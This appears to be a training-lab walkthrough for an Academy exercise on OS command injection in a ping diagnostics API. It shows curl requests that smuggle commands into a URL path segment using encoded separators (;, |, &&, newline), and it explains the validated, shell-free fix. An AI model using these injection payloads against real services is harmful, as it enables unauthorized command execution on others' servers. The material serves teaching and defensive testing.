# Walkthrough — Automation API: a ping target in the URL path

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:** `api-probe-01`
(Debian, `/bin/sh` = dash)

## 1. Get a key and read the API reference

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the OpenAPI document and look for operations that take a host:

   ```bash
   curl -s $NX/api/openapi.json | python3 -m json.tool | grep -n '"/v2/'
   ```

   `GET /v2/diagnostics/ping/{target}` takes the host from the URL path.

## 2. Use the endpoint normally

3. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/diagnostics/ping/app-01.nexaops.internal?count=1"
   ```

   The answer is JSON with the probe's raw `ping` output, one line per array item — a strong sign that a
   program runs on the server.

## 3. Test for a shell through the path

4. A `;` cannot be sent raw in every client, so encode it: `%3B` is `;`, `%20` a space.

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     "$NX/api/v2/diagnostics/ping/127.0.0.1%3Becho%20nexaops-%24((6*7))?count=1"
   ```

   The output ends with `nexaops-42`: arithmetic expansion only happens in a shell, so the decoded path segment
   reached `/bin/sh`.

## 4. Execute the objective

5. ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/diagnostics/ping/127.0.0.1%3Bwhoami?count=1"
   ```

   The last line of `output` is `svc-agent`. `%7Cwhoami` (`|`), `%26%26whoami` (`&&`) and `%0Awhoami` (a newline)
   work too.

The same request as raw HTTP:

```http
GET /api/v2/diagnostics/ping/127.0.0.1%3Bwhoami?count=1 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `api-probe-01` reports a `whoami` execution inside an `api.ping` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `.../ping/app-01.nexaops.internal` still works.
3. `.../ping/127.0.0.1%3Bwhoami` now answers `400` with `"target must be a host name or IP address."`.

## Why the fix works

```python
target = require_host(target)                                     # IP address or RFC 1123 host name
ctx.run(["ping", "-c", str(count), "-W", "2", "--", target])      # execve(): no shell
```

URL encoding is transport, not validation: by the time the application reads `target`, `%3B` is already `;`.
